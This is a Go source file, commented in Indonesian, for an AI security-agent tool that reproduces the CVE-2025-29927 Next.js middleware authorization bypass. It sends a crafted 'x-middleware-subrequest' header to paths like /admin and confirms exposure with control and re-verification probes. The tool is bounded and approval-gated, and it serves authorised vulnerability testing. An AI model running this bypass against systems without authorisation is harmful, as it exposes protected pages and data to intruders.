package tools

// nextjs_middleware_bypass — reproduksi CVE-2025-29927 (Next.js
// middleware authorization bypass) pada URL milik user.
//
// EKSPLOITASI NATIVE, BOUNDED (DESIGN/SECURITY.md §8):
//   - RiskLevel=high → gate manifest M-A (persetujuan user per task).
//   - Serangan ini TIDAK punya payload: satu header
//     `x-middleware-subrequest` dengan nilai TETAP — nama file middleware
//     diulang MAX_RECURSION_DEPTH (5) kali, dipisah ':'. Next.js memakai
//     header itu untuk mendeteksi subrequest internal; pada versi rentan
//     nilai dari klien luar tidak divalidasi, sehingga middleware
//     (termasuk pemeriksaan otorisasi) dilewati seluruhnya.
//     TIDAK ADA perintah, file, query, atau kredensial yang direlay model.
//   - Korpus path TETAP. Model boleh menyebut path (mis. "/admin") tetapi
//     TIDAK boleh menyebut host/URL: tiap nilai divalidasi harus diawali
//     '/', tanpa skema, tanpa '..', dan tanpa karakter kontrol. Host
//     selalu diambil dari param `targets`.
//   - Konfirmasi diferensial TIGA ARAH per path, bukan satu sinyal:
//       1. baseline tanpa header  → harus TERLINDUNGI (401/403 atau
//          redirect ke halaman login);
//       2. kontrol nilai 1×       → depth < 5, middleware tetap jalan,
//          jadi harus tetap terlindungi. Ini membuktikan bypass
//          disebabkan NILAI header yang spesifik, bukan sekadar
//          kehadiran header apa pun;
//       3. bypass nilai 5×       → 200, body non-trivial, bukan form
//          login, dan BUKAN halaman soft-404 (dibandingkan dengan probe
//          path acak yang tidak ada) — catch-all 200 tidak lolos.
//     Hit diverifikasi ulang: bypass diulang dengan nilai sama dan
//     baseline diulang tanpa header. Hit yang tidak lolos verifikasi
//     dihitung `unverified_hits` dan tidak pernah dilaporkan.
//   - Bila kontrol (nilai 1×) juga membuka akses, middleware dilewati
//     untuk SEMUA nilai header — mekanisme berbeda dari CVE ini dan
//     TIDAK diklaim sebagai CVE-2025-29927 (dihitung `control_exposed`).
//   - Tool tidak mencoba login, tidak mengirim kredensial, dan tidak
//     mengubah state target. Versi Next.js TIDAK diklaim (fingerprint
//     versi tidak andal); yang dilaporkan adalah perilaku teramati.
//   - Cap request keras per target; preview ≤ 500 karakter.
//
// Rentang rentan (NVD): >= 11.1.4 < 12.3.5, >= 13.0.0 < 13.5.9,
// >= 14.0.0 < 14.2.25, >= 15.0.0 < 15.2.3. Fixed: 12.3.5 / 13.5.9 /
// 14.2.25 / 15.2.3.

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"path/filepath"
	"regexp"
	"strings"
	"time"

	"agent1337/internal/registry"
)

const (
	// nextjsMaxReqPerTarget: anggaran request per target. Biaya pass
	// penuh yang DIJAMIN muat (TestNextJSCapCoversFullPass menjaga
	// sinkron):
	//
	//	probe soft-404 (path acak, header bypass)            = 1
	//	6 path × (baseline + varian1 + varian2)              = 18
	//	kontrol nilai 1× pada path yang hit                  = 1
	//	verifikasi: bypass diulang + baseline diulang        = 2
	//	----------------------------------------------------------
	//	total                                               = 22
	//
	// Cap 24 menyisakan ruang kepala. Sapuan berhenti pada hit pertama;
	// urutan tetap (slice) → deterministik.
	nextjsMaxReqPerTarget = 24

	nextjsPreviewLen = 500

	// nextjsSubrequestHeader: nama header yang dipakai Next.js untuk
	// mendeteksi subrequest internal.
	nextjsSubrequestHeader = "x-middleware-subrequest"

	// nextjsRecursionDepth: MAX_RECURSION_DEPTH di Next.js. Nilai header
	// dengan kedalaman >= angka ini membuat middleware dilewati.
	nextjsRecursionDepth = 5

	// nextjsMaxPaths: batas path yang diprobe per target (anggaran).
	nextjsMaxPaths = 6

	// nextjsMinBody: panjang minimum body 200 agar dianggap konten nyata,
	// bukan halaman kosong/placeholder.
	nextjsMinBody = 64
)

// nextjsBypass satu varian header: `base` adalah nama file middleware
// relatif ke root proyek (tanpa ekstensi). Nilai bypass = base diulang
// nextjsRecursionDepth kali; nilai kontrol = base satu kali (depth 1).
type nextjsBypass struct {
	name string
	base string
}

func (b nextjsBypass) value() string   { return nextjsRepeat(b.base, nextjsRecursionDepth) }
func (b nextjsBypass) control() string { return nextjsRepeat(b.base, 1) }

// nextjsBypasses: dua lokasi middleware yang umum. Urutan tetap →
// deterministik. `middleware` untuk middleware.js di root proyek,
// `src/middleware` untuk middleware.js di dalam src/.
var nextjsBypasses = []nextjsBypass{
	{name: "root", base: "middleware"},
	{name: "src", base: "src/middleware"},
}

// nextjsPaths: path terlindungi yang diprobe. Urutan tetap.
var nextjsPaths = []string{"/", "/admin", "/dashboard", "/account", "/settings", "/profile"}

// nextjsRepeat merangkai `name` `depth` kali dengan pemisah ':'.
func nextjsRepeat(name string, depth int) string {
	if depth <= 0 {
		return ""
	}
	parts := make([]string, depth)
	for i := range parts {
		parts[i] = name
	}
	return strings.Join(parts, ":")
}

// nextjsLoginFormRe penanda form login. Sengaja hanya pola kuat
// (password field / action login) supaya halaman biasa yang menyebut kata
// "login" tidak dianggap halaman login.
var nextjsLoginFormRe = regexp.MustCompile(`(?i)type=["']password["']|name=["']password["']|action=["'][^"']*(?:login|signin|sign-in)`)

// nextjsPathRe charset path yang diterima: huruf, angka, dan pemisah URL
// yang lazim. Menolak skema, spasi, kutip, dan karakter kontrol.
var nextjsPathRe = regexp.MustCompile(`^/[A-Za-z0-9._~!$&'()*+,;=:@%/-]*$`)

// nextjsProbe satu respons GET yang sudah dipotong.
type nextjsProbe struct {
	status    int
	location  string
	body      string
	length    int
	poweredBy string
}

// nextjsGet GET dengan header opsional (kosong = tanpa header) yang
// menghitung anggaran request. Redirect TIDAK diikuti: status 3xx dan
// Location adalah bukti kontrol middleware.
func nextjsGet(ctx context.Context, c *vulnClient, rawurl, header, value string, used *int, cap int) (nextjsProbe, error) {
	if *used >= cap {
		return nextjsProbe{}, errExploitBudget
	}
	*used++
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, rawurl, nil)
	if err != nil {
		return nextjsProbe{}, err
	}
	ua := c.ua
	if ua == "" {
		ua = exploitUA
	}
	req.Header.Set("User-Agent", ua)
	if header != "" {
		req.Header.Set(header, value)
	}
	resp, err := c.h.Do(req)
	if err != nil {
		return nextjsProbe{}, err
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, exploitMaxBody))
	return nextjsProbe{
		status:    resp.StatusCode,
		location:  resp.Header.Get("Location"),
		body:      string(body),
		length:    len(body),
		poweredBy: resp.Header.Get("X-Powered-By"),
	}, nil
}

// nextjsLoginish: Location mengarah ke halaman autentikasi.
func nextjsLoginish(loc string) bool {
	l := strings.ToLower(loc)
	for _, k := range []string{"login", "signin", "sign-in", "sign_in", "/auth", "auth/", "sso", "session"} {
		if strings.Contains(l, k) {
			return true
		}
	}
	return false
}

// nextjsProtected: baseline (tanpa header) menunjukkan kontrol middleware
// aktif. Hanya sinyal status yang dipakai — halaman login yang dirender
// dengan 200 sengaja TIDAK dihitung (false negative diterima; false
// positive lebih mahal).
func nextjsProtected(p nextjsProbe) bool {
	switch {
	case p.status == http.StatusUnauthorized || p.status == http.StatusForbidden:
		return true
	case p.status >= 300 && p.status < 400:
		return nextjsLoginish(p.location)
	}
	return false
}

// nextjsExposed: bypass benar-benar membuka konten terlindungi.
//   - status 200 dan body non-trivial;
//   - bukan form login (kalau middleware masih jalan, kita tidak sampai
//     ke sini, tapi aplikasi bisa merender login sendiri);
//   - bukan halaman soft-404: bila path acak yang tidak ada juga
//     menghasilkan 200 dengan panjang serupa, target memakai catch-all
//     dan "keterbukaan" itu tidak membuktikan apa pun.
func nextjsExposed(base, bypass, soft nextjsProbe) bool {
	if !nextjsProtected(base) {
		return false
	}
	if bypass.status != http.StatusOK {
		return false
	}
	if bypass.length < nextjsMinBody {
		return false
	}
	if nextjsLoginFormRe.MatchString(bypass.body) {
		return false
	}
	if soft.status == http.StatusOK && exploitSimilarLen(bypass.length, soft.length) {
		return false
	}
	return true
}

// nextjsBaseURL: skema+host+prefix path dari target. Path target
// diperlakukan sebagai prefix aplikasi (mis. https://host/app →
// probe https://host/app/admin). Hanya http/https yang diterima: skema
// lain tidak punya arti untuk target web dan hanya menambah permukaan
// aneh. Semua '/' di ujung dibuang supaya path probe tidak menghasilkan
// "//" (yang bisa berarti host/path berbeda di sebagian server).
func nextjsBaseURL(rawurl string) (string, error) {
	u, err := url.Parse(rawurl)
	if err != nil || u.Host == "" {
		return "", fmt.Errorf("URL tidak valid")
	}
	scheme := strings.ToLower(u.Scheme)
	if scheme != "http" && scheme != "https" {
		return "", fmt.Errorf("skema harus http atau https")
	}
	prefix := strings.TrimRight(u.EscapedPath(), "/")
	return scheme + "://" + u.Host + prefix, nil
}

// nextjsJoinPath merangkai base dengan path yang sudah divalidasi.
func nextjsJoinPath(base, p string) string {
	if p == "/" {
		return base + "/"
	}
	return base + p
}

// nextjsNormalizePaths memvalidasi daftar path dari model. Kosong = korpus
// tetap. Nilai tidak valid ditolak keras (bukan dibersihkan diam-diam),
// duplikat dibuang, urutan input dipertahankan, dan panjangnya dibatasi
// nextjsMaxPaths.
//
// Pemeriksaan '..' dan karakter kontrol dilakukan DUA kali: pada string
// mentah dan pada hasil PathUnescape, supaya traversal yang disandikan
// (%2e%2e) tidak lolos. Path yang dimulai '//' ditolak karena sebagian
// proxy/server memperlakukannya sebagai protocol-relative (host lain).
func nextjsNormalizePaths(raw string) ([]string, error) {
	if strings.TrimSpace(raw) == "" {
		out := make([]string, len(nextjsPaths))
		copy(out, nextjsPaths)
		return out, nil
	}
	var out []string
	seen := map[string]bool{}
	for _, p := range splitCommaList(raw) {
		if strings.Contains(p, "://") {
			return nil, fmt.Errorf("path %q memuat skema — hanya path yang boleh disebut, host diambil dari targets", p)
		}
		if !strings.HasPrefix(p, "/") {
			return nil, fmt.Errorf("path %q harus diawali '/'", p)
		}
		if strings.HasPrefix(p, "//") {
			return nil, fmt.Errorf("path %q dimulai '//' — bisa dibaca sebagai host lain", p)
		}
		if len(p) > 200 || !nextjsPathRe.MatchString(p) {
			return nil, fmt.Errorf("path %q memuat karakter yang tidak diizinkan", p)
		}
		for _, form := range []string{p, nextjsUnescape(p)} {
			if strings.Contains(form, "..") {
				return nil, fmt.Errorf("path %q memuat '..'", p)
			}
			for _, r := range form {
				if r < 0x20 || r == 0x7f {
					return nil, fmt.Errorf("path %q memuat karakter kontrol", p)
				}
			}
		}
		if seen[p] {
			continue
		}
		seen[p] = true
		out = append(out, p)
	}
	if len(out) == 0 {
		out = append(out, nextjsPaths...)
	}
	if len(out) > nextjsMaxPaths {
		out = out[:nextjsMaxPaths]
	}
	return out, nil
}

// nextjsUnescape meng-decode persen-encoding sekali; bila tidak valid,
// kembalikan input apa adanya (validasi lanjutan tetap memeriksanya).
func nextjsUnescape(p string) string {
	if u, err := url.PathUnescape(p); err == nil {
		return u
	}
	return p
}

// nextjsPreview membersihkan kutipan body untuk laporan.
func nextjsPreview(body string) string {
	return exploitPrintable(strings.TrimSpace(body), nextjsPreviewLen)
}

// nextjsLooksLikeNext: indikator ringan bahwa target memang Next.js
// (header X-Powered-By atau aset /_next/). Hanya untuk pelaporan.
func nextjsLooksLikeNext(p nextjsProbe) bool {
	if strings.Contains(strings.ToLower(p.poweredBy), "next.js") {
		return true
	}
	return strings.Contains(p.body, "/_next/")
}

// NextJSMiddlewareBypass membuat tool `nextjs_middleware_bypass`.
func NextJSMiddlewareBypass() *registry.Tool {
	return &registry.Tool{
		Name:        "nextjs_middleware_bypass",
		Version:     "1.0.0",
		Category:    "web",
		Kind:        registry.KindScanner,
		RiskLevel:   registry.RiskHigh,
		InputKind:   registry.InputNetwork,
		MitreID:     "T1190",
		MitreName:   "Exploit Public-Facing Application",
		ChainStates: []string{"confirmed", "bypass"},
		MaxTargets:  exploitMaxTargets,
		Description: "Reproduce CVE-2025-29927 (Next.js middleware authorization bypass) on user-approved sites: Next.js uses the x-middleware-subrequest header to detect internal subrequests, and affected versions (>= 11.1.4 < 12.3.5, >= 13.0.0 < 13.5.9, >= 14.0.0 < 14.2.25, >= 15.0.0 < 15.2.3) do not validate it from external clients, so a fixed corpus value (the middleware file name repeated five times) makes middleware-based authorization checks skip entirely. Confirmation is a three-way differential per path: the baseline must be protected, a control value at depth one must stay protected, and the depth-five value must return 200 content that is neither a login form nor a soft-404 page; the hit is then re-verified. No payload, command, file, or credential relay — the model may name paths but never hosts. A control that also bypasses is reported as a different mechanism and never claimed as this CVE. Version is not claimed (fingerprinting is unreliable). Requires user approval.",
		Params: []registry.Param{
			{Name: "targets", Type: registry.ParamURL, Required: true,
				Description: "Next.js application root URL(s), http(s)://host[:port][/basepath] (user-defined targets only); the base path is treated as an application prefix; may reference a previous task with task:<task_id>"},
			{Name: "paths", Type: registry.ParamString, Default: "",
				Description: "Comma-separated protected paths to probe, each starting with '/' (e.g. /admin,/dashboard). Hosts and full URLs are rejected — only paths are accepted. Default: the fixed corpus /,/admin,/dashboard,/account,/settings,/profile"},
			{Name: "timeout_ms", Type: registry.ParamInt, Default: int64(10000), Min: i64(500), Max: i64(30000),
				Description: "Per-request timeout in milliseconds"},
		},
		Run: runNextJSMiddlewareBypass,
	}
}

// nextjsResult satu baris artifact nextjs_middleware_bypass.jsonl.
type nextjsResult struct {
	Target         string `json:"target"`
	State          string `json:"state,omitempty"` // confirmed | none
	Path           string `json:"path,omitempty"`
	Technique      string `json:"technique,omitempty"` // root | src
	BaselineStatus int    `json:"baseline_status,omitempty"`
	BypassStatus   int    `json:"bypass_status,omitempty"`
	ControlStatus  int    `json:"control_status,omitempty"`
	Location       string `json:"location,omitempty"`
	Evidence       string `json:"evidence,omitempty"`
	Preview        string `json:"preview,omitempty"`
	Requests       int    `json:"requests"`
	Note           string `json:"note,omitempty"`
}

type nextjsOutcome struct {
	result   nextjsResult
	rows     []registry.Row
	counters map[string]int64
}

func runNextJSMiddlewareBypass(ctx context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	urls, err := exploitTargets(in.Params, ev)
	if err != nil {
		return registry.Output{}, err
	}
	if len(urls) == 0 {
		return registry.Output{}, fmt.Errorf("targets kosong")
	}

	timeoutMs := intParam(in.Params, "timeout_ms", 10000)
	if timeoutMs < 500 {
		timeoutMs = 500
	}
	if timeoutMs > 30000 {
		timeoutMs = 30000
	}

	paths, err := nextjsNormalizePaths(strParam(in.Params, "paths", ""))
	if err != nil {
		return registry.Output{}, err
	}
	if len(paths) > nextjsMaxPaths {
		paths = paths[:nextjsMaxPaths]
	}

	client := newExploitClient()
	client.h.Timeout = time.Duration(timeoutMs) * time.Millisecond

	counters := map[string]int64{}
	var results []nextjsResult
	var samples []string
	for i, target := range urls {
		if err := ctx.Err(); err != nil {
			return registry.Output{}, fmt.Errorf("dibatalkan")
		}
		ev.Progress(int64(i), int64(len(urls)))
		oc := nextjsOne(ctx, client, target, paths)
		for k, v := range oc.counters {
			counters[k] += v
			ev.Counter(k, v)
		}
		for _, r := range oc.rows {
			ev.Row(r)
		}
		results = append(results, oc.result)
		if oc.result.State == "confirmed" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("confirmed bypass middleware Next.js @ %s%s (varian=%s, baseline %d → bypass 200)",
				oc.result.Target, oc.result.Path, oc.result.Technique, oc.result.BaselineStatus))
		}
	}
	ev.Progress(1, 1)

	if len(samples) == 0 {
		samples = append(samples, "tidak ada bypass middleware Next.js yang terkonfirmasi")
	}

	notes := []string{
		"Eksploitasi BOUNDED: satu header `x-middleware-subrequest` dengan nilai TETAP (nama file middleware diulang 5×, MAX_RECURSION_DEPTH) — tidak ada payload, perintah, file, atau kredensial",
		fmt.Sprintf("korpus path tetap; model hanya boleh menyebut PATH (bukan host/URL); cap keras %d request/target, %d target, sapuan berhenti pada hit pertama", nextjsMaxReqPerTarget, exploitMaxTargets),
		"konfirmasi diferensial 3 arah: baseline tanpa header harus terlindungi, kontrol nilai 1× (depth < 5) harus TETAP terlindungi, bypass nilai 5× harus 200 berisi konten non-login dan bukan soft-404; hit diulang untuk verifikasi",
		"kontrol yang ikut membuka akses berarti middleware dilewati untuk semua nilai header — mekanisme berbeda, TIDAK diklaim sebagai CVE-2025-29927",
		"tool tidak mencoba login, tidak mengirim kredensial, dan tidak mengubah state target",
		"versi Next.js tidak diklaim (fingerprint tidak andal) — rentang rentan >= 11.1.4 < 12.3.5, >= 13.0.0 < 13.5.9, >= 14.0.0 < 14.2.25, >= 15.0.0 < 15.2.3; fixed 12.3.5 / 13.5.9 / 14.2.25 / 15.2.3",
	}

	var artifacts []registry.ArtifactRef
	if in.Workdir != "" {
		path := filepath.Join(in.Workdir, "nextjs_middleware_bypass.jsonl")
		if err := writeJSONL(path, results); err != nil {
			ev.Log("warn", "gagal menulis nextjs_middleware_bypass.jsonl: "+err.Error())
		} else {
			artifacts = append(artifacts, exploitArtifactRef(in.Workdir, "nextjs_middleware_bypass.jsonl", len(results)))
		}
	}

	return registry.Output{
		Summary: registry.SummarySpec{
			Tool: "nextjs_middleware_bypass", Status: "ok",
			Counters: counters,
			Samples:  samples,
			Notes:    notes,
		},
		Artifacts: artifacts,
	}, nil
}

// nextjsOne memproses satu target: probe soft-404 → sapuan path
// (baseline, varian, kontrol) → verifikasi. Deterministik: urutan path
// dan varian tetap.
func nextjsOne(ctx context.Context, c *vulnClient, target string, paths []string) nextjsOutcome {
	oc := nextjsOutcome{counters: map[string]int64{}}
	oc.result = nextjsResult{Target: target}
	used := 0
	finish := func() nextjsOutcome {
		oc.result.Requests = used
		return oc
	}
	fail := func(msg string) nextjsOutcome {
		oc.result.State = "none"
		oc.result.Note = msg
		oc.counters["errors"]++
		oc.rows = append(oc.rows, registry.Row{Target: target, State: "error", Detail: sanitizeDetail(msg)})
		return finish()
	}
	note := func(msg string) {
		if oc.result.Note == "" {
			oc.result.Note = msg
		} else {
			oc.result.Note += "; " + msg
		}
	}

	base, err := nextjsBaseURL(target)
	if err != nil {
		return fail("URL target tidak valid: " + err.Error())
	}

	// Probe soft-404: path acak yang tidak ada, dengan header bypass.
	// Bila target memakai catch-all 200, panjang body-nya jadi pembanding
	// untuk menolak "keterbukaan" palsu.
	softURL := base + "/_agent1337_" + exploitToken()
	soft, softErr := nextjsGet(ctx, c, softURL, nextjsSubrequestHeader, nextjsBypasses[0].value(), &used, nextjsMaxReqPerTarget)
	softOK := softErr == nil
	if !softOK {
		note("probe soft-404 gagal — target tidak dapat dibedakan dari catch-all")
	}

	nextSeen := false
	for _, p := range paths {
		if ctx.Err() != nil {
			break
		}
		if used >= nextjsMaxReqPerTarget {
			note("anggaran request habis sebelum sapuan selesai — cakupan terbatas")
			break
		}
		u := nextjsJoinPath(base, p)

		baseline, berr := nextjsGet(ctx, c, u, "", "", &used, nextjsMaxReqPerTarget)
		if berr != nil {
			if berr == errExploitBudget {
				break
			}
			continue // path ini tidak bisa dinilai; lanjut ke berikutnya
		}
		if nextjsLooksLikeNext(baseline) {
			nextSeen = true
		}
		if !nextjsProtected(baseline) {
			continue // path tidak terlindungi middleware: bukan kandidat
		}
		oc.counters["protected_paths"]++

		for _, bp := range nextjsBypasses {
			bypass, yerr := nextjsGet(ctx, c, u, nextjsSubrequestHeader, bp.value(), &used, nextjsMaxReqPerTarget)
			if yerr != nil {
				if yerr == errExploitBudget {
					break
				}
				continue
			}
			if nextjsLooksLikeNext(bypass) {
				nextSeen = true
			}
			if !nextjsExposed(baseline, bypass, soft) || !softOK {
				continue
			}

			// Kandidat hit. Kontrol: nilai 1× (depth < 5) harus TETAP
			// terlindungi — kalau tidak, mekanismenya lain.
			control, cerr := nextjsGet(ctx, c, u, nextjsSubrequestHeader, bp.control(), &used, nextjsMaxReqPerTarget)
			if cerr != nil {
				if cerr == errExploitBudget {
					break
				}
				continue
			}
			if nextjsExposed(baseline, control, soft) {
				oc.counters["control_exposed"]++
				note(fmt.Sprintf("%s terbuka juga dengan nilai kontrol 1× — middleware dilewati untuk semua nilai header, bukan pola CVE-2025-29927", p))
				continue
			}
			oc.counters["control_protected"]++

			// Verifikasi: ulangi bypass (nilai sama) dan baseline (tanpa
			// header). Keduanya harus mereproduksi hasil pertama.
			again, aerr := nextjsGet(ctx, c, u, nextjsSubrequestHeader, bp.value(), &used, nextjsMaxReqPerTarget)
			if aerr != nil {
				if aerr == errExploitBudget {
					break
				}
				continue
			}
			rebase, rerr := nextjsGet(ctx, c, u, "", "", &used, nextjsMaxReqPerTarget)
			if rerr != nil {
				if rerr == errExploitBudget {
					break
				}
				continue
			}
			if !nextjsExposed(baseline, again, soft) || !nextjsProtected(rebase) {
				oc.counters["unverified_hits"]++
				note("hit bypass tidak tereproduksi pada verifikasi — tidak dilaporkan")
				continue
			}

			// Terkonfirmasi.
			oc.result.State = "confirmed"
			oc.result.Path = p
			oc.result.Technique = bp.name
			oc.result.BaselineStatus = baseline.status
			oc.result.BypassStatus = bypass.status
			oc.result.ControlStatus = control.status
			oc.result.Location = baseline.location
			oc.result.Evidence = fmt.Sprintf("baseline %d (%s) → bypass 200 → kontrol %d; tereproduksi",
				baseline.status, nextjsLocOrDash(baseline.location), control.status)
			oc.result.Preview = nextjsPreview(bypass.body)
			oc.counters["confirmed"]++
			oc.counters["bypass"]++
			oc.rows = append(oc.rows, registry.Row{
				Target: target, State: "confirmed",
				Detail: sanitizeDetail(fmt.Sprintf("Next.js: middleware dilewati tanpa autentikasi pada %s (baseline %d%s, kontrol 1× tetap %d)",
					p, baseline.status, nextjsLocSuffix(baseline.location), control.status)),
				Extra: extraJSON(map[string]any{
					"path":            p,
					"technique":       bp.name,
					"baseline_status": baseline.status,
					"bypass_status":   bypass.status,
					"control_status":  control.status,
					"location":        baseline.location,
				}),
			})
			oc.rows = append(oc.rows, registry.Row{
				Target: target, State: "bypass",
				Detail: sanitizeDetail("konten terlindungi terbaca tanpa kredensial: " + oc.result.Preview),
				Extra:  extraJSON(map[string]any{"path": p, "technique": bp.name, "preview": oc.result.Preview}),
			})
			if nextSeen {
				oc.counters["nextjs_detected"]++
			}
			return finish()
		}
	}

	if oc.result.State == "" {
		oc.result.State = "none"
		if nextSeen {
			oc.counters["nextjs_detected"]++
		}
		if oc.counters["protected_paths"] == 0 {
			note("tidak ada path yang tampak terlindungi middleware (401/403/redirect login) — tidak ada kandidat")
		} else if oc.result.Note == "" {
			note("middleware tetap berjalan dengan nilai header bypass — target tampak sudah dipatch (>= 12.3.5/13.5.9/14.2.25/15.2.3)")
		}
	}
	return finish()
}

func nextjsLocOrDash(loc string) string {
	if loc == "" {
		return "tanpa Location"
	}
	return loc
}

func nextjsLocSuffix(loc string) string {
	if loc == "" {
		return ""
	}
	return " → " + loc
}
